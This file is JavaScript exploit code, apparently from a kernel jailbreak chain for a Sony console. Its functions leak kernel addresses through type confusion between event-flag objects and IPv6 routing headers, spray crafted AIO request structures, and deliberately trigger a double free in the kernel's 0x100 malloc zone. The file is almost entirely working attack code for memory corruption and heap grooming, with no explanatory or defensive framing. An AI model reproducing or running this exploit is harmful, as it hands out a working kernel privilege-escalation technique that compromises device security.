function leak_kaddrs() {
  logger.info('Leak evf started...');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('EVF_LEAK', 'leak evf start');
  }

  if (fn.close.invoke(rthdr_twins[1]) === -1) {
    throw new SyscallError(`Unable to close fd ${rthdr_twins[1]} !!`);
  }

  rthdr_twins[1] = 0;

  // type confuse a struct evf with a struct ip6_rthdr. the flags of the evf
  // must be set to >= 0xf00 in order to fully leak the contents of the rthdr
  let leaked = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    const evfs = new Array(NUM_HANDLES);

    for (let i = 0; i < evfs.length; i++) {
      const marker = (i << 0x10) | 0xf00;
      evfs[i] = fn.evf_create.invoke('', 0, marker);
    }

    get_rthdr(rthdr_twins[0], 0x80);

    const marker = arw.view(leak_rthdr0_addr).getInt32(0, true);
    const tag = marker & 0xffff;
    const idx = marker >>> 0x10;
    if (tag === 0xf00 && idx in evfs) {
      evf = evfs[idx];

      fn.evf_clear.invoke(evf, 0);
      fn.evf_set.invoke(evf, marker | 1);

      get_rthdr(rthdr_twins[0], 0x80);

      const new_marker = arw.view(leak_rthdr0_addr).getInt32(0, true);
      const new_tag = new_marker & 0xffff;
      const new_idx = new_marker >>> 0x10;
      if (new_tag === (tag | 1) && new_idx === idx) {
        logger.debug(`evf: ${evf.hex()}`);

        leaked = true;

        logger.debug(`Leaked evf after ${i} iterations !!`);

        evfs.splice(idx, 1);
      }
    }

    for (const evf of evfs) {
      fn.evf_delete.invoke(evf);
    }

    if (leaked) break;
  }

  if (!leaked) {
    throw new Error('Unable to leak evf !!');
  }

  logger.info('Leaked evf !!');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('EVF_LEAK', 'evf leaked');
  }

  // ip6_rthdr0 and evf obj are overlapped by now
  // corrupt ip6r0_len to leak (0xFF + 1) * 8 bytes [0x800] by setting the evf's flag
  fn.evf_clear.invoke(evf, 0);
  fn.evf_set.invoke(evf, 0xff << 8);

  hexdump(leak_rthdr0_addr, 0x80);

  // fields we use from evf:
  //   struct evf:
  //     0 u64 flags
  //     0x28 struct cv cv
  //     0x38 TAILQ_HEAD(struct evf_waiter) waiters
  //
  // evf.cv.cv_description = "evf cv"
  // string is located at the kernel's mapped ELF file
  evf_cv_addr = arw.view(leak_rthdr0_addr).getBInt(0x28, true);
  logger.debug(`evf_cv_addr: ${evf_cv_addr}`);

  // because of TAILQ_INIT(), we have:
  //
  // evf.waiters.tqh_last == &evf.waiters.tqh_first
  //
  // we now know the address of the kernel buffer we are leaking
  const kmalloc_addr = arw.view(leak_rthdr0_addr).getBInt(0x40, true).sub(0x38);
  logger.debug(`kmalloc_addr: ${kmalloc_addr}`);

  // allocate reqs1 arrays at 0x100 kmalloc zone
  const num_reqs = Math.floor(0x100 / SceKernelAioRWRequest.sizeof);
  const leak_ids = new Uint32Array(num_reqs * NUM_HANDLES);

  build_reqs1(num_reqs);

  // use reqs1 to fake a aio_info. set .ai_cred (offset 0x10) to offset 4 of
  // the reqs2 so crfree(ai_cred) will harmlessly decrement the .ar2_ticket
  // field
  reqs1.buf = kmalloc_addr.add(4);

  // use reqs1 to fake a aio_batch at offset 0x28.
  const spray_aio_batch = aio_batch.new(reqs1.addr.add(0x28));

  spray_aio_batch.ar3_num_reqs = 1;
  spray_aio_batch.ar3_reqs_left = 0;
  spray_aio_batch.ar3_state = AIO_STATE_COMPLETE;
  spray_aio_batch.ar3_done = 0;

  // .ar3_lock.lock_object.lo_flags = (
  //     LO_SLEEPABLE | LO_UPGRADABLE
  //     | LO_RECURSABLE | LO_DUPOK | LO_WITNESS
  //     | 6 << LO_CLASSSHIFT
  //     | LO_INITIALIZED
  // )
  spray_aio_batch.lock_object_flags = 0x67b0000;

  // .ar3_lock.lk_lock = LK_UNLOCKED
  spray_aio_batch.lock_object_lock = 1;

  logger.info('leak reqs2 started...');

  const leak_aio_entry = aio_entry.new(leak_rthdr0_addr);

  let reqs2;
  leaked = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    spray_aio(AIO_CMD_WRITE | AIO_CMD_MULTI, num_reqs, leak_ids);

    // out of bound read on adjacent malloc 0x80 memory
    get_rthdr(rthdr_twins[0], 0x800);

    for (let j = 1; j < 0x10; j++) {
      const aio_entry = leak_aio_entry[j];
      if (verify_reqs2(aio_entry)) {
        reqs2 = aio_entry;

        logger.debug(`Leaked reqs2 index: ${j}`);

        leaked = true;

        logger.debug(`Leaked reqs2 after ${i} iterations !!`);

        break;
      }
    }

    if (leaked) break;

    process_aio(AIO_OP_CANCEL | AIO_OP_POLL | AIO_OP_DELETE, leak_ids);
  }

  if (!leaked) {
    throw new Error('Unable to leak reqs2 !!');
  }

  logger.info('Leaked reqs2 !!');

  if (typeof diag !== 'undefined') {
    diag.checkpoint('REQS2_LEAK', 'reqs2 leaked');
  }

  hexdump(reqs2.addr, 0x80);

  // reqs1 is allocated from malloc 0x100 zone, so it must be aligned at 0xff..xx00
  reqs1_addr = reqs2.ar2_reqs1.alignDown(0x100);
  logger.debug(`reqs1_addr: ${reqs1_addr}`);

  // store for curproc leak later
  aio_info_addr = reqs2.ar2_info;
  logger.debug(`aio_info_addr: ${aio_info_addr}`);

  logger.info('Find target_id started...');

  let rest = 0;
  let found = false;
  for (let batch = 0; batch < leak_ids.length; batch += num_reqs) {
    process_aio(AIO_OP_CANCEL, leak_ids, batch, num_reqs);

    // out of bound read on adjacent malloc 0x80 memory
    get_rthdr(rthdr_twins[0], 0x800);

    if (reqs2.ar2_result.state === AIO_STATE_ABORTED) {
      target_id = leak_ids[batch];
      logger.debug(`target_id: ${target_id.hex()}`);

      leak_ids[batch] = 0;

      found = true;

      logger.debug(`Found target_id at batch ${batch / num_reqs} !!`);

      rest = batch + num_reqs;
      break;
    }
  }

  process_aio(AIO_OP_CANCEL, leak_ids, rest);
  process_aio(AIO_OP_POLL | AIO_OP_DELETE, leak_ids);

  if (!found) {
    throw new Error('Unable to find target_id !!');
  }

  logger.info('Found target_id !!');

  hexdump(reqs2.addr, 0x80);
}

function double_free_reqs1() {
  const num_batches = 2;
  const aio_ids = new Uint32Array(num_batches * AIO_MAX_NUM);

  build_reqs1(AIO_MAX_NUM);

  logger.info('Leak AIO queue entry started...');

  fn.evf_delete.invoke(evf);

  let leaked = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    spray_aio(AIO_CMD_READ | AIO_CMD_MULTI, AIO_MAX_NUM, aio_ids);

    const len = get_rthdr(rthdr_twins[0], 0x800);
    const ar2_cmd = arw.view(leak_rthdr0_addr).getInt32(0, true);
    if (len === 8 && ar2_cmd === AIO_CMD_READ) {
      leaked = true;

      logger.debug(`Leaked AIO queue entry after ${i} iterations !!`);

      process_aio(AIO_OP_CANCEL, aio_ids);

      break;
    }

    process_aio(AIO_OP_CANCEL | AIO_OP_POLL | AIO_OP_DELETE, aio_ids);
  }

  if (!leaked) {
    throw new Error('Unable to leak AIO queue entry !!');
  }

  logger.info('Leaked AIO queue entry !!');

  logger.info('Craft AIO queue entry started...');

  // overlap crafted reqs3 (aio_batch) with reqs2 (aio_entry)
  const spray_aio_entry = aio_entry.new(spray_rthdr0_addr);

  spray_aio_entry.ar2_ticket = 5;
  spray_aio_entry.ar2_info = reqs1_addr;
  spray_aio_entry.ar2_batch = reqs1_addr.add(0x28); // fake aio_batch offset

  logger.info('Crafted AIO queue entry !!');

  logger.info('Spray crafted AIO queue entry started...');

  if (fn.close.invoke(rthdr_twins[0]) === -1) {
    throw new SyscallError(`Unable to close fd ${rthdr_twins[0]} !!`);
  }

  rthdr_twins[0] = 0;

  let req_id;
  let overwritten = false;
  for (let i = 0; i < NUM_ATTEMPT; i++) {
    for (const sock of spray_socks) {
      set_rthdr(sock);
    }

    for (let batch = 0; batch < aio_ids.length; batch += AIO_MAX_NUM) {
      outs.fill(-1);

      process_aio(AIO_OP_CANCEL, aio_ids, batch, AIO_MAX_NUM);

      const req_idx = outs.indexOf(AIO_STATE_COMPLETE);
      if (req_idx !== -1) {
        logger.debug(`req_idx: ${req_idx}`);

        logger.debug(`Found req_idx at batch ${batch / AIO_MAX_NUM} after ${i} iterations !!`);

        const aio_req_idx = batch + req_idx;

        req_id = aio_ids[aio_req_idx];
        logger.debug(`req_id: ${req_id.hex()}`);

        aio_ids[aio_req_idx] = 0;

        overwritten = true;

        logger.debug(`Overwritten crafted AIO queue entry after ${i} iterations !!`);

        break;
      }
    }

    if (overwritten) break;
  }

  if (!overwritten) {
    throw new Error('Unable to overwite crafted AIO queue entry !!');
  }

  logger.info('Overwritten crafted AIO queue entry !!');

  process_aio(AIO_OP_POLL | AIO_OP_DELETE, aio_ids);

  const target_ids = new Uint32Array([req_id, target_id]);

  // enable deletion of target_ids
  process_aio(AIO_OP_POLL, target_ids);

  const status = outs.slice(0, 2);
  logger.debug(`target status: ${status.hex()}`);

  // double free on malloc 0x100 by:
  //   - freeing target_id's aio_object->reqs1
  //   - freeing req_id's aio_object->aio_entries[x]->ar2_info
  //   - ar2_info points to same addr as target_id's aio_object->reqs1
  //
  // PANIC: double free on the 0x100 malloc zone. important kernel data may alias
  process_aio(AIO_OP_DELETE, target_ids);

  // we reclaim first since the sanity checking here is longer which makes it
  // more likely that we have another process claim the memory
  try {
    logger.info('Make pktopts twins...');

    // RESTORE: double freed memory has been reclaimed with harmless data
    // PANIC: 0x100 malloc zone pointers aliased
    make_pktopts_twins();

    logger.info(`Made pktopts twins: ${pktopts_twins} !!`);
  } finally {
    const errs = outs.slice(0, 2);

    logger.debug(`delete errors: ${errs.hex()}`);

    process_aio(AIO_OP_POLL, target_ids);

    const status = outs.slice(0, 2);

    logger.debug(`target status: ${status.hex()}`);

    if (status[0] !== SCE_KERNEL_ERROR_ESRCH) {
      throw new Error('Bad delete of corrupt AIO request');
    }

    if (errs.some((v) => v !== 0)) {
      throw new Error('Bad delete of ID pair');
    }
  }

  const leak_aio_entry = aio_entry.new(leak_rthdr0_addr);

  let found = false;
  for (let i = 0; i < spray_socks.length; i++) {
    get_rthdr(spray_socks[i], 0x80);

    if (leak_aio_entry.ar2_ticket === 4) {
      logger.info(`Found dirty rthdr: ${spray_socks[i]} !!`);

      rthdr_twins[0] = spray_socks[i];
      logger.debug(`dirty_fd: ${rthdr_twins[0]}`);

      found = true;

      // remove dirty from list
      spray_socks.splice(i, 1);

      // free rthdr from rest of sockets
      for (const sock of spray_socks) {
        free_rthdr(sock);
      }

      // replace dirty with new socket
      spray_socks.push(make_socket(AF_INET6, SOCK_DGRAM));

      break;
    }
  }

  if (!found) {
    throw new Error('Unable to find dirty rthdr !!');
  }

  if (typeof diag !== 'undefined') {
    diag.checkpoint('REQS1_LEAK', 'crafted aio queue entry ready');
  }
}

function verify_reqs2(aio_entry) {
  // heap addresses are prefixed with 0xffff_xxxx
  // xxxx is randomized on boot
  //
  // heap_prefixes is a array of randomized prefix bits from a group of heap
  // address candidates. if the candidates truly are from the heap, they must
  // share a common prefix
  const heap_prefixes = [];
  const verify_prefix = (v) => {
    const word3 = v.shr(0x30).and(0xffff);
    if (word3.neq(0xffff)) {
      throw new Error(`${v} not a kernel pointer !!`);
    }

    const word2 = v.shr(0x20).and(0xffff);
    if (word2.neq(0xffff)) {
      heap_prefixes.push(word2);
    }
  };

  try {
    if (aio_entry.ar2_cmd !== AIO_CMD_WRITE) {
      return false;
    }

    verify_prefix(aio_entry.ar2_reqs1);
    verify_prefix(aio_entry.ar2_info);
    verify_prefix(aio_entry.ar2_batch);

    // check reqs2.ar2_result.state
    // state is actually a 32-bit value but the allocated memory was
    // initialized with zeros. all padding bytes must be 0 then
    if (aio_entry.ar2_result.state <= 0 || aio_entry.ar2_result.state > AIO_STATE_ABORTED) {
      return false;
    }

    if (aio_entry.ar2_result._pad !== 0) {
      return false;
    }

    // reqs2.ar2_file must be NULL since we passed a bad file descriptor to
    // aio_submit_cmd()
    if (aio_entry.ar2_file.neq(0)) {
      return false;
    }

    // aio_entry._unk2 can be NULL
    if (aio_entry._unk2.neq(0)) {
      verify_prefix(aio_entry._unk2);
    }

    verify_prefix(aio_entry.ar2_qentry);

    return heap_prefixes.every((v, _, a) => v.eq(a[0]));
  } catch (e) {
    return false;
  }
}

